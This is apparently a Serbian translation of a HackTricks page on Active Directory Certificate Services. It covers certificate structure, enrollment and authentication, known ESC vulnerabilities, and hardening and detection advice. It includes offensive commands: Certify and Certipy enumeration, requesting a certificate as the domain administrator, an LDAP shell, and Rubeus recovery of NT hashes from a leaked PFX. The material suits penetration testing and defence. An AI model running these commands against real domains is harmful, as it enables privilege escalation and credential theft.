# <span class="translation-source-anchor" id="ad-certificates"></span>AD сертификати

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>Uvod

### <span class="translation-source-anchor" id="components-of-a-certificate"></span>Компоненте сертификата

- **Субјект** сертификата означава његовог власника.
- **Јавни кључ** је упарен са приватним кључем како би се сертификат повезао са његовим правим власником.
- **Период важења**, дефинисан датумима **NotBefore** и **NotAfter** , означава период током којег је сертификат важећи.
- Јединствени **серијски број**, који додељује сертификационо тело (CA), идентификује сваки сертификат.
- **Издавалац** означава CA које је издало сертификат.
- **SubjectAlternativeName** омогућава навођење додатних имена за субјект, чиме се повећава флексибилност идентификације.
- **Основна ограничења** одређују да ли је сертификат намењен CA-у или крајњем ентитету и дефинишу ограничења његове употребе.
- **Проширене употребе кључа (EKU)** дефинишу посебне намене сертификата, попут потписивања кода или шифровања е-поште, помоћу идентификатора објеката (OID-ова).
- **Алгоритам потписа** наводи метод којим се сертификат потписује.
- **Потпис**, креиран помоћу приватног кључа издаваоца, гарантује аутентичност сертификата.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="special-considerations"></span>Посебна разматрања

- **Алтернативна имена субјекта (SAN-ови)** проширују применљивост сертификата на више идентитета, што је кључно за сервере са више домена. Безбедни поступци издавања су од суштинског значаја за спречавање ризика од лажног представљања, које нападачи могу да изведу манипулацијом спецификацијом SAN-а.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="certificate-authorities-cas-in-active-directory-ad"></span>Сертификациона тела (CA) у Active Directory-ју (AD)

AD CS препознаје сертификате CA-а у AD шуми преко наменских контејнера, од којих сваки има посебну улогу:<sup>[[4]](#references)</sup>

- Контејнер **Certification Authorities** садржи поуздане сертификате основних CA-а.
- Контејнер **Enrolment Services** садржи детаље о корпоративним CA-овима и њиховим предлошцима сертификата.
- Објекат **NTAuthCertificates** садржи сертификате CA-а овлашћене за AD аутентификацију.
- Контејнер **AIA (Authority Information Access)** омогућава проверу ланца сертификата помоћу сертификата посредничких и унакрсних CA-а.

### <span class="translation-source-anchor" id="certificate-acquisition-client-certificate-request-flow"></span>Преузимање сертификата: ток захтева за клијентски сертификат

1. Процес захтева почиње тако што клијенти проналазе корпоративни CA.
2. Након генерисања пара јавног и приватног кључа, креира се CSR који садржи јавни кључ и друге детаље.
3. CA proverava CSR u odnosu na dostupne predloške sertifikata i izdaje sertifikat na osnovu dozvola predloška.
4. Po odobrenju, CA potpisuje sertifikat svojim privatnim ključem i vraća ga klijentu.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="certificate-templates"></span>Predlošci sertifikata

Definisani u AD-u, ovi predlošci određuju podešavanja i dozvole za izdavanje sertifikata, uključujući dozvoljene EKU-ove i prava za upisivanje ili izmenu, koja su ključna za upravljanje pristupom uslugama sertifikovanja.<sup>[[4]](#references)</sup>

**Važna je verzija šeme predloška.** Zastareli predlošci **v1** (na primer, ugrađeni predložak **WebServer** ) nemaju nekoliko savremenih opcija za sprovođenje pravila. Istraživanje **ESC15/EKUwu** pokazalo je da kod **predložaka v1** podnosilac zahteva može u CSR da ugradi **Application Policies/EKU-ove** koji imaju **prednost u odnosu na** EKU-ove podešene u predlošku, što omogućava izdavanje sertifikata za autentifikaciju klijenta, agenta za upisivanje, ili potpisivanje koda, uz samo prava za upisivanje. Dajte prednost **predlošcima v2/v3**, uklonite ili zamenite podrazumevane predloške v1 i precizno ograničite EKU-ove na predviđenu namenu.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="certificate-enrollment"></span>Upisivanje sertifikata

Postupak upisivanja sertifikata pokreće administrator koji **kreira predložak sertifikata**, a zatim ga **objavljuje** Enterprise Certificate Authority (CA). Time predložak postaje dostupan klijentima za upisivanje. To se postiže dodavanjem naziva predloška u polje `certificatetemplates` objekta u Active Directory-ju.<sup>[[4]](#references)</sup>

Da bi klijent mogao da zatraži sertifikat, moraju mu se dodeliti **prava za upisivanje** . Ta prava su definisana bezbednosnim deskriptorima predloška sertifikata i same Enterprise CA. Dozvole moraju biti dodeljene na obe lokacije da bi zahtev bio uspešan.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="template-enrollment-rights"></span>Prava za upisivanje u predložak

Ova prava se navode pomoću stavki za kontrolu pristupa (ACE), koje definišu dozvole kao što su:<sup>[[4]](#references)</sup>

- Prava **Certificate-Enrollment** i **Certificate-AutoEnrollment** , od kojih je svako povezano sa određenim GUID-ovima.
- **ExtendedRights**, koja omogućavaju sve proširene dozvole.
- **FullControl/GenericAll**, koja omogućavaju potpunu kontrolu nad predloškom.

### <span class="translation-source-anchor" id="enterprise-ca-enrollment-rights"></span>Prava za upisivanje u Enterprise CA

Prava CA opisana su u njenom bezbednosnom deskriptoru, kojem se može pristupiti putem konzole za upravljanje Certificate Authority. Neka podešavanja čak omogućavaju udaljeni pristup korisnicima sa ograničenim privilegijama, što može predstavljati bezbednosni rizik.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="additional-issuance-controls"></span>Dodatne kontrole izdavanja

Mogu se primeniti određene kontrole, kao što su:<sup>[[4]](#references)</sup>

- **Odobrenje rukovodioca**: Zahtevi ostaju na čekanju dok ih ne odobri rukovodilac sertifikata.
- **Agenti za upisivanje i ovlašćeni potpisi**: Određuju broj potrebnih potpisa na CSR-u i neophodne OID-ove pravila za aplikacije.

### <span class="translation-source-anchor" id="methods-to-request-certificates"></span>Načini podnošenja zahteva za sertifikate

Sertifikati se mogu zatražiti putem:<sup>[[4]](#references)</sup>

1. **Protokola za upis klijentskih sertifikata u Windowsu** (MS-WCCE), korišćenjem DCOM interfejsa.
2. **Udaljenog protokola ICertPassage** (MS-ICPR), putem imenovanih cevi ili TCP/IP-a.
3. **Veb-interfejsa za upis sertifikata**, uz instaliranu ulogu Certificate Authority Web Enrollment.
4. **Usluge za upis sertifikata** (CES), u kombinaciji sa uslugom Certificate Enrollment Policy (CEP).
5. **Usluge za upis mrežnih uređaja** (NDES) za mrežne uređaje, korišćenjem protokola Simple Certificate Enrollment Protocol (SCEP).

Korisnici Windowsa mogu da zatraže sertifikate i putem grafičkog interfejsa (`certmgr.msc` ili `certlm.msc`) ili alatki komandne linije (`certreq.exe` ili komande PowerShell-a `Get-Certificate`).

```bash
# Example of requesting a certificate using PowerShell
Get-Certificate -Template "User" -CertStoreLocation "cert:\\CurrentUser\\My"
```

## <span class="translation-source-anchor" id="certificate-authentication"></span>Autentifikacija sertifikatom

Active Directory (AD) podržava autentifikaciju sertifikatom, prvenstveno koristeći protokole **Kerberos** i **Secure Channel (Schannel)** .<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="kerberos-authentication-process"></span>Proces Kerberos autentifikacije

U procesu Kerberos autentifikacije, zahtev korisnika za Ticket Granting Ticket (TGT) potpisuje se **privatnim ključem** korisnikovog sertifikata. Kontroler domena obavlja nekoliko provera ovog zahteva, uključujući **važenje**, **lanac sertifikata** i **status opoziva** sertifikata. Provere obuhvataju i potvrdu da sertifikat potiče iz pouzdanog izvora, kao i proveru da li je izdavalac prisutan u **skladištu sertifikata NTAUTH**. Uspešno obavljene provere dovode do izdavanja TGT-a. Objekat **`NTAuthCertificates`** u AD-u, koji se nalazi na adresi:

```bash
CN=NTAuthCertificates,CN=Public Key Services,CN=Services,CN=Configuration,DC=<domain>,DC=<com>
```

ima ključnu ulogu u uspostavljanju poverenja za autentifikaciju sertifikatom.<sup>[[4]](#references)</sup>

Od uvođenja ažuriranja **KB5014754** , savremena Kerberos autentifikacija sertifikatima uglavnom zavisi od **jačine mapiranja**, a ne samo od EKU-ova.<sup>[[2]](#references)</sup> U ojačanim šumama:

- Sertifikat koji sadrži samo **UPN/DNS SAN** možda više nije dovoljan za prijavljivanje.
- KDC daje prednost **čvrstom povezivanju**, obično putem **bezbednosnog proširenja SID** (`1.3.6.1.4.1.311.25.2`) ili čvrstog eksplicitnog mapiranja u `altSecurityIdentities`.
- Ako sertifikatu nedostaje čvrsto mapiranje, kontroleri domena u režimu kompatibilnosti beleže **Kdcsvc događaj ID 39/41** , a u režimu sprovođenja odbijaju autentifikaciju.
- U kombinovanim napadnim putanjama važni su **ESC9/ESC16** jer uklanjaju SID proširenje iz izdatih sertifikata; napadači se zatim oslanjaju na eksplicitna mapiranja ili URL formate SAN SID-a tamo gde ih napadna putanja podržava.

### <span class="translation-source-anchor" id="secure-channel-schannel-authentication"></span>Autentifikacija putem Secure Channel (Schannel)

Schannel omogućava bezbedne TLS/SSL veze. Tokom rukovanja, klijent predstavlja sertifikat koji, ako se uspešno proveri, omogućava pristup.<sup>[[5]](#references)</sup> Mapiranje sertifikata na AD nalog može da obuhvati Kerberosovu funkciju **S4U2Self** ili **alternativno ime subjekta (SAN)** u sertifikatu, između ostalih metoda.<sup>[[4]](#references)</sup>

Schannel je ujedno praktična rezervna opcija kada **PKINIT** nije dostupan. На пример, ако контролер домена нема одговарајући сертификат **Smart Card Logon** , алати `certipy auth`/PKINIT можда неће успети да прибаве TGT, али се исти сертификат и даље може користити за аутентификацију и LDAP операције преко **LDAPS** или **LDAP StartTLS** .

### <span class="translation-source-anchor" id="ad-certificate-services-enumeration"></span>Набрајање AD Certificate Services

AD-ове услуге сертификата могу се набројати помоћу LDAP упита, чиме се откривају информације о **Enterprise Certificate Authorities (CA)** и њиховим конфигурацијама. Ово је доступно сваком кориснику који је аутентификован на домену, без посебних привилегија.<sup>[[4]](#references)</sup> Алати као што су **[Certify](https://github.com/GhostPack/Certify)** и **[Certipy](https://github.com/ly4k/Certipy)** користе се за набрајање и процену рањивости у AD CS окружењима.<sup>[[6]](#references)</sup>

Команде за коришћење ових алата обухватају:

```bash
# Enumerate trusted root CA certificates, Enterprise CAs, and web endpoints
Certify.exe cas

# Identify vulnerable templates and dump relevant permissions
Certify.exe find /vulnerable
Certify.exe find /showAllPermissions
Certify.exe pkiobjects /showAdmins

# Certipy 5.x enumeration focused on enabled/vulnerable templates
certipy find -enabled -vulnerable -hide-admins -u john@corp.local -p Passw0rd -dc-ip 10.10.10.10

# Save JSON/CSV output for offline review or BloodHound correlation
certipy find -json -output corp_adcs -u john@corp.local -p Passw0rd -dc-ip 10.10.10.10

# Request a certificate over the Web Enrollment endpoint or DCOM/RPC
certipy req -web -ca corp-CA -target ca.corp.local -template WebServer -upn john@corp.local -dns www.corp.local
certipy req -ca corp-CA -target ca.corp.local -template User -upn administrator@corp.local -sid S-1-5-21-...-500

# Use the issued certificate either for PKINIT or directly for LDAP Schannel auth
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10 -ldap-shell

# Enumerate Enterprise CAs and certificate templates with certutil
certutil.exe -TCAInfo
certutil -v -dstemplate
```

### <span class="translation-source-anchor" id="certify-enumeration-flags-and-pkinit-with-rubeus"></span>Заставице за набрајање у Certify-ју и PKINIT помоћу Rubeus-а

Следеће варијанте команде Certify задржавају своје засебне филтере и опције за излаз.<sup>[[6]](#references)</sup>

```bash
# Enumerate trusted root CA certificates, Enterprise CAs and HTTP enrollment endpoints
# Useful flags: /domain, /path, /hideAdmins, /showAllPermissions, /skipWebServiceChecks
Certify.exe cas [/ca:SERVER\ca-name | /domain:domain.local | /path:CN=Configuration,DC=domain,DC=local] [/hideAdmins] [/showAllPermissions] [/skipWebServiceChecks]

# Identify vulnerable certificate templates and filter for common abuse cases
Certify.exe find
Certify.exe find /vulnerable [/currentuser]
Certify.exe find /enrolleeSuppliesSubject   # ESC1 candidates (CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT)
Certify.exe find /clientauth                # templates with client-auth EKU
Certify.exe find /showAllPermissions        # include template ACLs in output
Certify.exe find /json /outfile:C:\Temp\adcs.json

# Enumerate PKI object ACLs (Enterprise PKI container, templates, OIDs) – useful for ESC4/ESC7 discovery
Certify.exe pkiobjects [/domain:domain.local] [/showAdmins]

# Use Certipy for enumeration and identifying vulnerable templates
certipy find -vulnerable -u john@corp.local -p Passw0rd -dc-ip 172.16.126.128

# Enumerate Enterprise CAs and certificate templates with certutil
certutil.exe -TCAInfo
certutil -v -dstemplate
```

Rubeus такође може да користи PFX сертификат заштићен лозинком за PKINIT аутентификацију и да затражи TGT. Опциони прекидач `/getcredentials` тражи U2U сервисну карту и покушава да поврати NT хеш налога:<sup>[[7]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:<USER> /certificate:C:\temp\leaked.pfx /password:<PFX_PASSWORD> /getcredentials /ptt
```

За злоупотребу шаблона и CA специфичну за ESC погледајте [Ескалација привилегија у AD CS домену](ad-certificates/domain-escalation.md).

---

## <span class="translation-source-anchor" id="recent-vulnerabilities--security-updates-2022-2025"></span>Недавне рањивости и безбедносне исправке (2022–2025)

| Godina | ИД / Назив | Утицај | Кључни закључци |
|------|-----------|--------|----------------|
| 2022 | **CVE-2022-26923** – „Certifried“ / ESC6 | *Ескалација привилегија* лажирањем сертификата налога рачунара током PKINIT аутентификације. | Исправка је укључена у безбедносне исправке од **10. маја 2022.** Контроле ревизије и строгог мапирања уведене су кроз **KB5014754**; окружења би сада требало да буду у режиму *Full Enforcement* .  |
| 2023 | **CVE-2023-35350 / 35351** | *Даљинско извршавање кода* у AD CS улогама Web Enrollment (certsrv) и CES. | Јавно доступни PoC примери су малобројни, али су рањиве IIS компоненте често изложене у интерним мрежама. Исправка је објављена у оквиру Patch Tuesday-а за **јул 2023.**  |
| 2024 | **CVE-2024-49019** – „EKUwu“ / ESC15 | У **шаблонима v1**, подносилац захтева са правима за упис може да угради **Application Policies/EKU-ове** у CSR, који имају предност над EKU-овима шаблона, чиме се добијају сертификати за аутентификацију клијента, агента за упис или потписивање кода. | Исправљено од **12. новембра 2024.**. Замените или надјачајте шаблоне v1 (нпр. подразумевани WebServer), ограничите EKU-ове на предвиђену намену и ограничите права за упис. |

### <span class="translation-source-anchor" id="microsoft-hardening-timeline-kb5014754"></span>Microsoftov vremenski okvir za pooštravanje bezbednosti (KB5014754)

Microsoft je uveo uvođenje u tri faze (Kompatibilnost → Revizija → Sprovođenje) kako bi Kerberos autentifikaciju pomoću sertifikata udaljio od slabih implicitnih mapiranja. Od **11. februara 2025.**, kontroleri domena automatski prelaze u režim **potpunog sprovođenja** ako vrednost registratora `StrongCertificateBindingEnforcement` nije podešena. Microsoft je kasnije izmenio vremenski okvir tako da je povratak u režim kompatibilnosti moguć do bezbednosnog ažuriranja od **9. septembra 2025.** <sup>[[2]](#references)</sup> Administratori treba da:

1. Instaliraju zakrpe na sve kontrolere domena i AD CS servere (iz maja 2022. ili novije).
2. Prate događaje ID 39/41 zbog slabih mapiranja tokom faze *revizije* .
3. Ponovo izdaju sertifikate za autentifikaciju klijenata sa novim **SID proširenjem** ili konfigurišu snažna ručna mapiranja pre nego što sprovođenje blokira slaba mapiranja.

### <span class="translation-source-anchor" id="operator-notes-for-hardened-forests"></span>Napomene za operatore u ojačanim šumama

- **ESC1/ESC6 sami po sebi više nisu cela priča** u okruženjima od 2025. nadalje. Ako zatražite sertifikat za drugog glavnog korisnika, obično vam je potreban i artefakt snažnog mapiranja, kao što je SID proširenje ili eksplicitno mapiranje.
- **ESC15 (EKUwu)** je uglavnom koristan u okruženjima bez zakrpa, jer bezopasne predloške **v1** , kao što je **WebServer** , pretvara u sertifikate sposobne za autentifikaciju ili rad kao agent za upis tako što ubacuje **Application Policies**. Kerberos PKINIT i dalje proverava EKU-ove, ali **LDAP Schannel** takođe uzima u obzir Application Policies, zbog čega zloupotreba zasnovana na LDAP-u ostaje relevantna.<sup>[[1]](#references)</sup>
- **ESC16** je podešavanje koje važi za ceo CA: ako CA globalno onemogući bezbednosno SID proširenje, svaki izdati sertifikat vraća se na slabije ponašanje mapiranja, osim ako napadački lanac ne ubaci SID u nekom drugom podržanom formatu.
- **Prava ESC7 su različita:** dodela prava `ManageCA` na CA može da omogući promene podešavanja kao što je `EDITF_ATTRIBUTESUBJECTALTNAME2` (ESC6), dok `ManageCertificates` upravlja odobravanjem zahteva. Eksplicitno pravilo „Odbij“ za prava upravljača sertifikatima može da blokira taj način odobravanja čak i kada postoji i pravilo „Dozvoli“; pre povezivanja podešavanja i predložaka procenite efektivnu ACL listu CA-a. Pogledajte [Microsoftovu procenu ACL liste CA-a](https://learn.microsoft.com/en-us/defender-for-identity/security-assessment-edit-vulnerable-ca-setting).

---

## <span class="translation-source-anchor" id="detection--hardening-enhancements"></span>Poboljšanja otkrivanja i ojačavanja bezbednosti

* **Senzor AD CS za Defender for Identity (2023–2024)** sada prikazuje procene bezbednosnog stanja za ESC1–ESC8/ESC11 i generiše upozorenja u realnom vremenu, kao što su *„Izdavanje sertifikata kontrolera domena za računar koji nije kontroler domena“* (ESC8) i *„Sprečavanje upisa sertifikata sa proizvoljnim pravilima aplikacije“* (ESC15). Uverite se da su senzori instalirani na svim AD CS serverima kako biste iskoristili prednosti ovih otkrivanja.<sup>[[3]](#references)</sup>
* Onemogućite opciju **„Navedite u zahtevu“** u svim predlošcima ili strogo ograničite njenu primenu; dajte prednost eksplicitno definisanim vrednostima SAN/EKU.
* Uklonite **Any Purpose** ili **No EKU** iz predložaka, osim ako nisu apsolutno neophodni (rešava scenarije ESC2).
* Za osetljive predloške (npr. WebServer / CodeSigning) zahtevajte **odobrenje rukovodioca** ili namenski tok rada agenta za upis.
* Ograničite veb-upis (`certsrv`) i CES/NDES krajnje tačke na pouzdane mreže ili ih smestite iza autentifikacije klijentskim sertifikatom.
* Nametnite šifrovanje RPC upisa (`certutil -setreg CA\InterfaceFlags +IF_ENFORCEENCRYPTICERTREQUEST`) da biste ublažili ESC11 (RPC relay). Ova zastavica je **podrazumevano uključena**, ali se često onemogućava za zastarele klijente, čime se ponovo otvara rizik od relay napada.
* Обезбедите **крајње тачке за упис засноване на IIS-у** (CES/Certsrv): онемогућите NTLM где је то могуће или захтевајте HTTPS + Extended Protection да бисте блокирали ESC8 релеје.

Процените ESC11 на хосту на ком је покренут CA, а који може бити сервер-члан домена, а не контролер домена. Прочитајте `InterfaceFlags` активног CA-а у `HKLM\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration`; вредност која не може да се прочита или недостаје значи да је резултат непознат, а не да је RPC шифровање онемогућено. Непостављени бит `IF_ENFORCEENCRYPTICERTREQUEST` представља траг у конфигурацији, али су и даље потребни доступна крајња тачка за RPC упис, подаци за потврду идентитета који се могу изнудити и употребљив шаблон сертификата. За ESC8, сам HTTP NTLM изазов није довољан: потврдите да постоји функционална крајња тачка за упис.

---

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [EKUwu: Није само још један AD CS ESC](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)
- [2] [KB5014754: Промене у аутентификацији заснованој на сертификатима на контролерима домена Windows-а](https://support.microsoft.com/en-us/topic/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers-ad2c23b0-15d8-4340-a468-4d4f3b188f16)
- [3] [Процене безбедносног стања сертификата — Microsoft Defender for Identity](https://learn.microsoft.com/en-us/defender-for-identity/security-posture-assessments/certificates)
- [4] [Certified Pre-Owned: Злоупотреба услуга сертификата Active Directory](https://www.specterops.io/assets/resources/Certified_Pre-Owned.pdf)
- [5] [Шта је SSL/TLS аутентификација клијента и како функционише?](https://comodosslstore.com/blog/what-is-ssl-tls-client-authentication-how-does-it-work.html)
- [6] [GhostPack/Certify](https://github.com/GhostPack/Certify)
- [7] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)

{{#include ../../banners/hacktricks-training.md}}
